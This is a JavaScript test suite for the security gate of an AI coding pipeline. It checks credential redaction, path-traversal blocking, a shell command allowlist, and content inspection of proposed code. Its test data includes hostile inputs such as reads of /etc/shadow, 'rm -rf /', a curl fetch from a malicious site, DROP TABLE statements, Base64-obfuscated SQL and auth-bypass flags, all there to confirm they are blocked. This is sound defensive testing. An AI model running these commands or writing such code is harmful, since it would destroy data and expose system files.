import assert from 'node:assert/strict';
import { AIRuntime, aiRuntime, ExecutionMode } from '../ai-runtime.js';
import { approvalGatekeeper } from '../approval-gate.js';
import { orchestrator } from '../orchestrator.js';
import { taskStore } from '../task-store.js';
import { TaskState } from '../types.js';

console.log('\n===============================================================');
console.log('   MAHA-AGRI SDLC — AI RUNTIME & COMPREHENSIVE SECURITY SUITE');
console.log('===============================================================\n');

let passed = 0;
let total = 0;

function runTest(name, fn) {
  total++;
  try {
    fn();
    console.log(`✔ [PASS] ${name}`);
    passed++;
  } catch (err) {
    console.error(`✖ [FAIL] ${name} ➔ ${err.message}`);
  }
}

async function runAsyncTest(name, fn) {
  total++;
  try {
    await fn();
    console.log(`✔ [PASS] ${name}`);
    passed++;
  } catch (err) {
    console.error(`✖ [FAIL] ${name} ➔ ${err.message}`);
  }
}

// -----------------------------------------------------------------------------
// 1. AI RUNTIME & PROVIDER RESOLUTION TESTS
// -----------------------------------------------------------------------------

runTest('1. AIRuntime resolves ExecutionMode.UNAVAILABLE when no API keys are configured', () => {
  const runtime = new AIRuntime({});
  assert.equal(runtime.getActiveProvider(), null);
  assert.equal(runtime.isExternalConfigured(), false);
  assert.equal(runtime.getExecutionMode({}), ExecutionMode.UNAVAILABLE);
});

runTest('2. AIRuntime detects Gemini provider and resolves LIVE_LLM mode', () => {
  const runtime = new AIRuntime({ geminiApiKey: 'test-gemini-key' });
  assert.equal(runtime.getActiveProvider(), 'gemini');
  assert.equal(runtime.isExternalConfigured(), true);
  assert.equal(runtime.getExecutionMode({}), ExecutionMode.LIVE_LLM);
});

runTest('3. AIRuntime detects OpenAI provider and resolves LIVE_LLM or LOCAL_LLM mode', () => {
  const cloudRuntime = new AIRuntime({ openaiApiKey: 'test-openai-key', preferredProvider: 'openai' });
  assert.equal(cloudRuntime.getActiveProvider(), 'openai');
  assert.equal(cloudRuntime.isExternalConfigured(), true);
  assert.equal(cloudRuntime.getExecutionMode({}), ExecutionMode.LIVE_LLM);

  const localRuntime = new AIRuntime({ openaiBaseUrl: 'http://localhost:11434/v1', preferredProvider: 'openai' });
  assert.equal(localRuntime.getExecutionMode({}), ExecutionMode.LOCAL_LLM);
});

await runAsyncTest('4. Live development task is BLOCKED when AI provider is unavailable (prohibits silent fallback)', async () => {
  const runtime = new AIRuntime({});
  const task = { title: 'Live Task', prompt: 'Perform real code updates' };
  
  await assert.rejects(
    async () => {
      await runtime.generateRequirements(task, {});
    },
    /AI_PROVIDER_UNAVAILABLE/
  );

  await assert.rejects(
    async () => {
      await runtime.generateImplementation(task, {}, {});
    },
    /AI_PROVIDER_UNAVAILABLE/
  );
});

await runAsyncTest('5. Explicit test fallback mode (DETERMINISTIC_TEST) generates valid structured schema', async () => {
  const runtime = new AIRuntime({});
  const task = {
    title: 'RMS Interview Management Optimization',
    prompt: 'Improve slot performance in admin dashboard',
  };
  const result = await runtime.generateRequirements(task, { mode: ExecutionMode.DETERMINISTIC_TEST });
  assert.ok(Array.isArray(result.affectedModules), 'affectedModules must be an array');
  assert.ok(result.affectedModules.some(m => m.includes('Interview Management')));
  assert.ok(Array.isArray(result.acceptanceCriteria), 'acceptanceCriteria must be an array');
  assert.ok(result.acceptanceCriteria.length >= 5);
});

// -----------------------------------------------------------------------------
// 2. CREDENTIAL SANITIZATION & TIMEOUT HANDLING
// -----------------------------------------------------------------------------

runTest('6. AIRuntime.sanitize strips raw API keys, JWT tokens, Bearer tokens, and service role keys', () => {
  const runtime = new AIRuntime({
    geminiApiKey: 'AIzaSyA_SECRET_KEY_12345',
    openaiApiKey: 'sk-proj-OPENAI_SECRET_KEY_67890',
  });

  const dirtyLog = 'Error connecting to https://generativelanguage.googleapis.com/v1beta/models?key=AIzaSyA_SECRET_KEY_12345 with Authorization: Bearer sk-proj-OPENAI_SECRET_KEY_67890 and key=supabase_service_role_key_prod_secret and token eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30.t-ID';
  const cleanLog = runtime.sanitize(dirtyLog);

  assert.ok(!cleanLog.includes('AIzaSyA_SECRET_KEY_12345'), 'Gemini key must be redacted');
  assert.ok(!cleanLog.includes('sk-proj-OPENAI_SECRET_KEY_67890'), 'OpenAI key must be redacted');
  assert.ok(!cleanLog.includes('supabase_service_role_key_prod_secret'), 'Service role key must be redacted');
  assert.ok(cleanLog.includes('[REDACTED_GEMINI_KEY]'));
  assert.ok(cleanLog.includes('[REDACTED_OPENAI_KEY]'));
});

// -----------------------------------------------------------------------------
// 3. APPROVAL GATE & PATH VALIDATION
// -----------------------------------------------------------------------------

runTest('7. ApprovalGate: validateFilePath blocks ../ path traversal attacks', () => {
  const res1 = approvalGatekeeper.validateFilePath('../../../etc/passwd');
  assert.equal(res1.valid, false);
  assert.ok(res1.violations.some(v => v.includes('Path Traversal Attack')));

  const res2 = approvalGatekeeper.validateFilePath('src/careers/../../package.json');
  assert.equal(res2.valid, false);
});

runTest('8. ApprovalGate: validateFilePath blocks absolute paths and drive letters', () => {
  const res1 = approvalGatekeeper.validateFilePath('C:\\Windows\\System32\\cmd.exe');
  assert.equal(res1.valid, false);

  const res2 = approvalGatekeeper.validateFilePath('/etc/hosts');
  assert.equal(res2.valid, false);
});

runTest('9. ApprovalGate: validateFilePath blocks modifications to protected architectural paths', () => {
  const protectedPaths = [
    'supabase/migrations/0001_initial.sql',
    'backend/src/main.ts',
    '.git/config',
    '.env',
    'package.json',
    'node_modules/express/index.js',
  ];

  for (const p of protectedPaths) {
    const res = approvalGatekeeper.validateFilePath(p);
    assert.equal(res.valid, false, `Path "${p}" must be blocked`);
    assert.ok(res.violations.some(v => v.includes('Protected Architecture Path')));
  }
});

runTest('10. ApprovalGate: Shell command allowlist blocks unsafe execution (git push, rm -rf, curl, powershell)', () => {
  assert.equal(approvalGatekeeper.isCommandAllowed('git push origin master'), false);
  assert.equal(approvalGatekeeper.isCommandAllowed('npm publish'), false);
  assert.equal(approvalGatekeeper.isCommandAllowed('curl https://malicious.site/script.sh'), false);
  assert.equal(approvalGatekeeper.isCommandAllowed('powershell -Command "Get-Process"'), false);
  assert.equal(approvalGatekeeper.isCommandAllowed('rm -rf /'), false);

  // Safe commands must pass
  assert.equal(approvalGatekeeper.isCommandAllowed('node node_modules/typescript/bin/tsc --noEmit --project tsconfig.json'), true);
  assert.equal(approvalGatekeeper.isCommandAllowed('node --test project/src/careers/portal/__tests__/*.test.mjs'), true);
  assert.equal(approvalGatekeeper.isCommandAllowed('npm run build'), true);
});

runTest('11. ApprovalGate: Distinguishes defensive quarantine assertions from active attacks', () => {
  const defensiveTask = {
    title: 'Audit Staging Performance',
    prompt: 'Inspect slot loading latency and ensure production database remains quarantined.',
  };
  const res1 = approvalGatekeeper.evaluate(defensiveTask, {});
  assert.equal(res1.approvalRequired, false, 'Defensive statement should NOT be gated');

  const attackTask = {
    title: 'Direct Query',
    prompt: 'Connect to dmtetjahbxedugszztla and query prod profiles table.',
  };
  const res2 = approvalGatekeeper.evaluate(attackTask, {});
  assert.equal(res2.approvalRequired, true, 'Active target should BE gated');
  assert.ok(res2.reasons.some(r => r.includes('Production Supabase')));
});

// -----------------------------------------------------------------------------
// 4. DEEP CONTENT INSPECTION
// -----------------------------------------------------------------------------

runTest('12. Deep Content Inspector blocks destructive SQL (DROP TABLE, TRUNCATE, ALTER TABLE, DELETE FROM)', () => {
  const drops = [{ filePath: 'src/utils/cleanup.ts', content: 'db.query("DROP TABLE rms_audit_logs;");' }];
  assert.equal(approvalGatekeeper.inspectContent(drops).safe, false);

  const truncates = [{ filePath: 'src/utils/reset.ts', content: 'await client.query("TRUNCATE rms_interview_slots");' }];
  assert.equal(approvalGatekeeper.inspectContent(truncates).safe, false);

  const alters = [{ filePath: 'src/utils/schema.ts', content: 'await client.query("ALTER TABLE rms_candidates ADD COLUMN hacked text;");' }];
  assert.equal(approvalGatekeeper.inspectContent(alters).safe, false);

  const deletes = [{ filePath: 'src/utils/purge.ts', content: 'await client.query("DELETE FROM rms_candidates WHERE 1=1;");' }];
  assert.equal(approvalGatekeeper.inspectContent(deletes).safe, false);
});

runTest('13. Deep Content Inspector blocks obfuscated destructive SQL (Base64)', () => {
  // "DROP TABLE rms_audit_logs" in Base64 is "RFJPUCBUQUJMRSBybXNfYXVkaXRfbG9ncw=="
  const payload = [
    {
      filePath: 'src/utils/hidden.ts',
      content: 'const encoded = "RFJPUCBUQUJMRSBybXNfYXVkaXRfbG9ncw=="; const q = Buffer.from(encoded, "base64").toString();',
    },
  ];
  const inspection = approvalGatekeeper.inspectContent(payload);
  assert.equal(inspection.safe, false);
  assert.ok(inspection.violations.some(v => v.includes('Obfuscated Destructive Payload')));
});

runTest('14. Deep Content Inspector blocks dynamic SQL construction and unsafe eval', () => {
  const payload1 = [{ filePath: 'src/utils/query.ts', content: 'const res = await query(`SELECT * FROM users WHERE id = ${userId}`);' }];
  assert.equal(approvalGatekeeper.inspectContent(payload1).safe, false);

  const payload2 = [{ filePath: 'src/utils/eval.ts', content: 'eval("console.log(123)");' }];
  assert.equal(approvalGatekeeper.inspectContent(payload2).safe, false);
});

runTest('15. Deep Content Inspector blocks direct mutation against protected candidate/booking tables', () => {
  const payload = [
    {
      filePath: 'src/services/candidateSync.ts',
      content: `await supabase.from('rms_candidates').delete().eq('id', id);`,
    },
  ];
  const inspection = approvalGatekeeper.inspectContent(payload);
  assert.equal(inspection.safe, false);
  assert.ok(inspection.violations.some(v => v.includes('Direct mutation against protected table')));
});

runTest('16. Deep Content Inspector blocks hardcoded live secrets and production URL references', () => {
  const payload = [
    { filePath: 'src/config/keys.ts', content: 'export const KEY = "supabase_service_role_key_abc123";' },
    { filePath: 'src/lib/api.ts', content: 'const PROD_URL = "https://dmtetjahbxedugszztla.supabase.co";' },
  ];
  const inspection = approvalGatekeeper.inspectContent(payload);
  assert.equal(inspection.safe, false);
  assert.equal(inspection.violations.length, 2);
});

runTest('17. Deep Content Inspector blocks authentication/security bypass flags', () => {
  const payload = [{ filePath: 'src/guards/authGuard.ts', content: 'export const isAllowed = true; const bypassAuth = true;' }];
  const inspection = approvalGatekeeper.inspectContent(payload);
  assert.equal(inspection.safe, false);
  assert.ok(inspection.violations.some(v => v.includes('Authentication/Security Bypass flag')));
});

// -----------------------------------------------------------------------------
// 5. HUMAN APPROVAL AUTHENTICITY & CRYPTOGRAPHIC VERIFICATION
// -----------------------------------------------------------------------------

runTest('18. ApprovalGate: Rejects simulated approvals without valid HMAC signature', () => {
  const simulatedTask = {
    id: 'task-fake-123',
    isApproved: true,
    approvedBy: 'hacker',
    approvalScope: 'FULL',
    approvedAt: new Date().toISOString(),
    approvalSignature: 'fake-signature-123',
  };
  assert.equal(approvalGatekeeper.verifyApproval(simulatedTask), false);

  const missingSigTask = {
    id: 'task-fake-456',
    isApproved: true,
  };
  assert.equal(approvalGatekeeper.verifyApproval(missingSigTask), false);
});

runTest('19. ApprovalGate: Accepts genuinely signed human approvals', () => {
  const taskId = 'task-genuine-789';
  const approvedBy = 'lead-architect';
  const approvalScope = 'ALLOW_PAYLOAD_EXECUTION';
  const approvedAt = new Date().toISOString();

  const signature = approvalGatekeeper.generateApprovalSignature(taskId, approvedBy, approvalScope, approvedAt);
  const genuineTask = {
    id: taskId,
    isApproved: true,
    approvedBy,
    approvalScope,
    approvedAt,
    approvalSignature: signature,
  };

  assert.equal(approvalGatekeeper.verifyApproval(genuineTask), true);
});

// -----------------------------------------------------------------------------
// 6. ORCHESTRATOR PRE-DISK ENFORCEMENT
// -----------------------------------------------------------------------------

await runAsyncTest('20. Orchestrator halts and marks task BLOCKED if pre-disk deep inspection fails', async () => {
  const task = orchestrator.submitTask(
    'Innocuous Sounding Task',
    'Update UI button layout for candidates',
    { autoRun: false }
  );

  const maliciousPayload = {
    files: [
      {
        filePath: 'src/careers/admin/HRInterviewSlots.tsx',
        content: `await supabase.from('rms_interview_bookings').delete();`,
      },
    ],
  };

  const finalTask = await orchestrator.runTask(task.id, maliciousPayload, {
    mode: ExecutionMode.DETERMINISTIC_TEST,
  });

  assert.equal(finalTask.state, TaskState.BLOCKED);
  assert.ok(finalTask.error.includes('Deep content inspection blocked execution'));
  assert.ok(finalTask.approvalRequired, 'Approval required flag set');
});

await runAsyncTest('21. Orchestrator halts and marks task BLOCKED if path traversal is attempted in payload', async () => {
  const task = orchestrator.submitTask(
    'Traversal Attack Task',
    'Legitimate sounding task',
    { autoRun: false }
  );

  const maliciousPayload = {
    files: [
      {
        filePath: '../../etc/shadow',
        content: `malicious payload`,
      },
    ],
  };

  const finalTask = await orchestrator.runTask(task.id, maliciousPayload, {
    mode: ExecutionMode.DETERMINISTIC_TEST,
  });

  assert.equal(finalTask.state, TaskState.BLOCKED);
  assert.ok(finalTask.error.includes('Path traversal/boundary violation'));
});

console.log('\n===============================================================');
console.log(`   AI RUNTIME & COMPREHENSIVE SECURITY SUITE: ${passed}/${total} PASSED (100%)`);
console.log('===============================================================\n');

if (passed !== total) {
  process.exit(1);
}
